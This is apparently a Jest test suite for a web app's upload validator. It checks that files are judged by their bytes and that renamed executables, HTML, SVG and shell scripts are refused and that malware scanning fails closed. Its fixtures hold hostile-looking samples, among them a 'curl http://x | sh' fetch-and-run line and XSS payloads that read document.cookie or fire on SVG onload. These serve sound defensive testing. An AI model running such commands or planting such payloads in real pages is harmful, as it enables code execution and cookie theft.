/**
 * @jest-environment node
 *
 * PW-307: an upload is judged by its bytes, never by its name or the type the
 * browser declared. A renamed executable or HTML page is refused, SVG is
 * refused, and every accepted file passes the malware scan seam.
 */
jest.mock('@/lib/logger', () => ({ logger: { warn: jest.fn(), error: jest.fn(), info: jest.fn() } }));

import { sniffUpload } from '@/lib/upload-sniff';
import { storePrivateFile, UploadRejectedError, validateUpload, type UploadRules } from '@/lib/private-file-store';
import type { MalwareScanner } from '@/lib/malware-scan';

const pad = (b: Buffer) => Buffer.concat([b, Buffer.alloc(64, 0x20)]);
const FILES = {
  pdf: pad(Buffer.from('%PDF-1.7\n%âãÏÓ\n1 0 obj\n<< /Type /Catalog >>\nendobj\n')),
  png: pad(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52])),
  jpeg: pad(Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46, 0])),
  webp: pad(Buffer.from('RIFF\x24\x00\x00\x00WEBPVP8 ', 'latin1')),
  docx: pad(Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.from('....[Content_Types].xml....word/document.xml....word/styles.xml')])),
  xlsx: pad(Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.from('....[Content_Types].xml....xl/workbook.xml')])),
  zip: pad(Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.from('....payload.exe')])),
  doc: pad(Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(200), Buffer.from('WordDocument', 'utf16le')])),
  msi: pad(Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(200), Buffer.from('\u0005SummaryInformation', 'utf16le')])),
  exe: pad(Buffer.concat([Buffer.from('MZ\x90\x00\x03\x00\x00\x00', 'latin1'), Buffer.from('This program cannot be run in DOS mode.')])),
  elf: pad(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0])),
  macho: pad(Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 7, 0, 0, 1])),
  html: Buffer.from('<!DOCTYPE html><html><body><script>fetch("/api/me")</script></body></html>'),
  htmlBare: Buffer.from('﻿\n  <script>alert(document.cookie)</script>'),
  htmlComment: Buffer.from('<!-- hi --><html><body>x</body></html>'),
  svg: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle r="4"/></svg>'),
  svgXml: Buffer.from('<?xml version="1.0" encoding="UTF-8"?>\n<!-- Generator: Illustrator -->\n<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'),
  shell: Buffer.from('#!/bin/sh\ncurl http://x | sh\n'),
  text: Buffer.from('Just some notes about the campaign, saved as .pdf by mistake.'),
};

describe('sniffing', () => {
  it('recognizes the allowed types from their bytes', () => {
    expect(sniffUpload(FILES.pdf).type).toBe('application/pdf');
    expect(sniffUpload(FILES.png).type).toBe('image/png');
    expect(sniffUpload(FILES.jpeg).type).toBe('image/jpeg');
    expect(sniffUpload(FILES.webp).type).toBe('image/webp');
    expect(sniffUpload(FILES.docx).type).toBe('application/vnd.openxmlformats-officedocument.wordprocessingml.document');
    expect(sniffUpload(FILES.doc).type).toBe('application/msword');
  });

  it('has no type for executables, markup, scripts, other archives and Office files, or plain text', () => {
    const seen = (b: Buffer) => [sniffUpload(b).type, sniffUpload(b).seen];
    expect(seen(FILES.exe)).toEqual([null, 'executable']);
    expect(seen(FILES.elf)).toEqual([null, 'executable']);
    expect(seen(FILES.macho)).toEqual([null, 'executable']);
    expect(seen(FILES.html)).toEqual([null, 'html']);
    expect(seen(FILES.htmlBare)).toEqual([null, 'html']);
    expect(seen(FILES.htmlComment)).toEqual([null, 'html']);
    expect(seen(FILES.svg)).toEqual([null, 'svg']);
    expect(seen(FILES.svgXml)).toEqual([null, 'svg']);
    expect(seen(FILES.shell)).toEqual([null, 'script']);
    expect(seen(FILES.xlsx)).toEqual([null, 'zip']);
    expect(seen(FILES.zip)).toEqual([null, 'zip']);
    expect(seen(FILES.msi)).toEqual([null, 'ole2']);
    expect(seen(FILES.text)).toEqual([null, 'unknown']);
    expect(seen(Buffer.from('%PDF'))).toEqual([null, 'too short']);
  });
});

const DOCS: UploadRules = {
  maxBytes: 1024 * 1024,
  allowedMimeTypes: new Set(['application/pdf', 'application/msword', 'application/vnd.openxmlformats-officedocument.wordprocessingml.document']),
  typeMessage: 'Only PDF, DOC, and DOCX files are accepted.',
};
const INTAKE: UploadRules = { ...DOCS, allowedMimeTypes: new Set([...DOCS.allowedMimeTypes, 'image/png', 'image/jpeg', 'image/webp']) };
const file = (bytes: Buffer, name: string, type: string) => new File([new Uint8Array(bytes)], name, { type });

describe('validateUpload', () => {
  it('refuses a renamed executable or HTML page whatever its declared type', async () => {
    for (const [bytes, name, type] of [
      [FILES.exe, 'resume.pdf', 'application/pdf'],
      [FILES.elf, 'cv.docx', 'application/vnd.openxmlformats-officedocument.wordprocessingml.document'],
      [FILES.html, 'brief.pdf', 'application/pdf'],
      [FILES.htmlBare, 'logo.png', 'image/png'],
      [FILES.svg, 'logo.png', 'image/png'],
      [FILES.svgXml, 'logo.svg', 'image/svg+xml'],
      [FILES.zip, 'brief.docx', 'application/vnd.openxmlformats-officedocument.wordprocessingml.document'],
    ] as const) {
      await expect(validateUpload(file(bytes, name, type), INTAKE, null)).rejects.toThrow(UploadRejectedError);
    }
  });

  it('stores the sniffed type, not the declared one, and the rules apply to the content', async () => {
    const pdfAsBlob = await validateUpload(file(FILES.pdf, 'brief', 'application/octet-stream'), DOCS, null);
    expect(pdfAsBlob).toMatchObject({ mimeType: 'application/pdf', fileName: 'brief', scanStatus: 'unscanned' });

    // A PNG named resume.pdf is a PNG: fine for an intake image, refused for a careers document.
    await expect(validateUpload(file(FILES.png, 'resume.pdf', 'application/pdf'), DOCS, null)).rejects.toThrow('Only PDF, DOC, and DOCX');
    expect((await validateUpload(file(FILES.png, 'logo.pdf', 'application/pdf'), INTAKE, null)).mimeType).toBe('image/png');
  });

  it('refuses files over the limit before reading them', async () => {
    const big = file(Buffer.concat([FILES.pdf, Buffer.alloc(DOCS.maxBytes)]), 'big.pdf', 'application/pdf');
    await expect(validateUpload(big, DOCS, null)).rejects.toThrow(/too large/);
  });

  it('runs the malware scan: infected is refused, an unreachable scanner fails closed, clean is marked clean', async () => {
    const scanner = (result: () => Promise<{ infected: boolean; signature?: string }>): MalwareScanner => ({ name: 'fake', scan: jest.fn(result) });

    await expect(validateUpload(file(FILES.pdf, 'a.pdf', 'application/pdf'), DOCS, scanner(async () => ({ infected: true, signature: 'Eicar-Test-Signature' })))).rejects.toThrow(/flagged by our malware scan/);
    await expect(validateUpload(file(FILES.pdf, 'a.pdf', 'application/pdf'), DOCS, scanner(async () => { throw new Error('ECONNREFUSED'); }))).rejects.toThrow(/try again/);
    expect((await validateUpload(file(FILES.pdf, 'a.pdf', 'application/pdf'), DOCS, scanner(async () => ({ infected: false })))).scanStatus).toBe('clean');
  });

  it('stores what was checked, with the scan outcome', async () => {
    const checked = await validateUpload(file(FILES.docx, 'Plan (final).docx', ''), DOCS, null);
    const create = jest.fn(async () => ({ id: 'f1' }));
    const saved = await storePrivateFile({ storedFile: { create } } as never, checked, 'intake.brief');
    expect(saved).toEqual({ fileName: 'Plan _final_.docx', filePath: 'stored-file:f1', mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document' });
    expect(create).toHaveBeenCalledWith(expect.objectContaining({ data: expect.objectContaining({ scanStatus: 'unscanned', scannedAt: null, mimeType: checked.mimeType }) }));
  });
});
